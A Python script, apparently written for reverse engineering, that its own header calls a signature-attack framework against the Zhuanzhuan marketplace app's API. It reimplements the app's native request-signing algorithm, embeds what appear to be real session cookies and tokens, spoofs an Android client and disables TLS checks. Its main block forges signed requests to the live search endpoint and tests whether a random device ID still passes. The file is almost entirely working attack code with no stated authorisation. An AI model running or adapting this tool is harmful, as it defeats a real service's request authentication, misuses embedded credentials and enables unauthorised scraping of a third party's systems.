#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""转转签名攻击通用框架 v1: 任意接口 + 任意参数 + 完整签名链。

用于验证:
A. 同一凭据对其它需签名接口是否通用
B. tk(deviceId) 绑定关系: 换 deviceId 是否仍通过
C. 最小凭据集: 仅 id58+tk 是否足够
"""
import hashlib, json, sys, time
from urllib.parse import quote_plus, urlencode
import requests, urllib3
urllib3.disable_warnings()

DEVICE_ID = "418ED8FB2AA91B81CF03719079BEB69C"
ID58 = "3F2+NGrcqtIzy4r3IcsOAg=="
IDZZ = "RfgQKGrcqs+0FRRwWjhTAg=="
GOODS_TOKEN = '"ae33c9139df4edd432f6d7c6815fefe2,Xypz8fqS2+DV+quua3umqwOVYFM1yNkSpk/RS0mPgXgLi++iqKrr4JALV8R0rpa+/lx8FGWc5etVqWfQWpCsSw=="'

SKIP_PARAM = {"logId","reqUid","logStr","clientIp","version","appType","token",
              "UPLOADED_LOGFILE_KEY","UPLOADED_LOGFILE_NAME","lat","lon",
              "headerMap","cookieMap","realUrl"}

def is_legal(s):
    if s is None or len(s) > 1024 or s in SKIP_PARAM:
        return False
    return all((c.isalnum() or c == '_') for c in s) and len(s) > 0

def get_sort_params(params):
    sb = ""
    for k in sorted(params.keys()):
        if k:
            sb += k + "=" + ("" if params.get(k) is None else str(params[k]))
    return quote_plus(sb, safe="-_.*")

def make_stream(payload, device_id):
    n, m = len(payload), len(device_id)
    return bytes(payload[(2*i) % n] ^ device_id[(2*i+1) % m] for i in range(n))

def native_get_sign(payload, device_id):
    data = payload.encode("utf-8"); did = device_id.encode("utf-8")
    stream = make_stream(data, did)
    return "%032x" % int.from_bytes(hashlib.md5(stream + b"smiletozz").digest(), "big")

def build_sign(headers, body_params, query_params, device_id, zztk=""):
    reqT = str(int(time.time() * 1000))
    m = {}
    for name in headers:
        if name.lower() == "cookie":
            continue
        if is_legal(name) and headers.get(name) is not None:
            m[name] = headers[name]
    m["zztk"] = zztk
    m["zzReqT"] = reqT
    for k, v in body_params.items():
        if is_legal(k) and v is not None and v != "null" and v != "undefined":
            m[k] = v
    for k, v in query_params.items():
        if is_legal(k) and v is not None and v != "null" and v != "undefined":
            m[k] = v
    all_param = "|".join(m.keys())
    sp = get_sort_params(m)
    sign = native_get_sign(sp, device_id) if sp else ""
    return all_param, sign, reqT, sp

def attack(url, body, query, device_id, cookie_extra="", headers_extra=None, method="POST", name=""):
    headers = {
        "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 12; HONOR SDY-AN00 Build/SKQ1.220521.001)",
        "Accept": "application/json",
        "Accept-Encoding": "gzip",
        "Connection": "keep-alive",
        "Host": "app.zhuanzhuan.com",
        "Content-Type": "application/x-www-form-urlencoded; charset=utf-8",
    }
    if headers_extra:
        headers.update(headers_extra)
    cookie = f"id58={ID58}; tk={device_id}; idzz={IDZZ}; goods-token={GOODS_TOKEN}; app-os=android; brand=HONOR; model=SDY-AN00; networktype=WIFI; v=12.18.5; t=15; zz_t=15"
    if cookie_extra:
        cookie += "; " + cookie_extra
    all_param, sign, reqT, sp = build_sign(headers, body, query, device_id)
    if method == "GET":
        final_url = url + ("?" if query else "") + urlencode(query)
    else:
        final_url = url + ("?" if query else "") + urlencode(query)
    final_headers = dict(headers)
    final_headers["Cookie"] = cookie
    final_headers["zzReqAllParam"] = all_param
    final_headers["zzReqSign"] = sign
    final_headers["zzReqT"] = reqT
    final_headers["zzht"] = "a_15"
    try:
        if method == "POST":
            r = requests.post(final_url, data=body, headers=final_headers, timeout=20, verify=False)
        else:
            r = requests.get(final_url, headers=final_headers, timeout=20, verify=False)
        txt = r.text[:900]
        try:
            j = r.json()
            rc = j.get("respCode", j.get("code", j.get("errno", "?")))
            preview = json.dumps(j, ensure_ascii=False)[:500]
            verdict = "PASS" if rc in ("0", 0, "0000", 200) else ("FAIL(-1)" if rc in ("-1", -1) else f"CODE={rc}")
        except Exception:
            verdict = f"HTTP{r.status_code} non-json"
            preview = txt[:300]
        print(f"[{verdict}] {name}")
        print(f"    url: {url[:100]}")
        print(f"    body_keys: {list(body.keys()) if isinstance(body, dict) else 'raw'}")
        print(f"    resp: {preview}")
        print(f"    allParam: {all_param[:160]}")
        print(f"    sign: {sign}")
    except Exception as e:
        print(f"[ERR] {name}: {e}")
    print()

if __name__ == "__main__":
    # A1: 主 search 复测 (基线)
    attack("https://app.zhuanzhuan.com/zz/transfer/search",
           {"keyword": "iphone 13", "pagesize": "20", "usePgParam": "1",
            "requestmark": str(int(time.time()*1000)),
            "sessionStr": '{"pageName":"search","page":1}',
            "search_9_0_0": "B", "searchAccurateFilterAB": "2", "recModelAB": "1",
            "changeIntention": "0", "b2cInfoCardAB": "A", "searchStandardPropertiesAB": "1",
            "searchWord": "iphone 13"},
           {}, DEVICE_ID, name="A1 main search (baseline)")

    # A2: 换 deviceId (tk 值换成随机, 签名也用随机) -> 验证 tk 绑定是否强校验
    attack("https://app.zhuanzhuan.com/zz/transfer/search",
           {"keyword": "iphone 13", "pagesize": "20", "usePgParam": "1",
            "requestmark": str(int(time.time()*1000)),
            "sessionStr": '{"pageName":"search","page":1}',
            "search_9_0_0": "B", "searchAccurateFilterAB": "2", "recModelAB": "1",
            "changeIntention": "0", "b2cInfoCardAB": "A", "searchStandardPropertiesAB": "1",
            "searchWord": "iphone 13"},
           {}, "812A05E664D581B3F1C2D3E4A5B6C7D8", name="A2 random deviceId+tk (binding test)")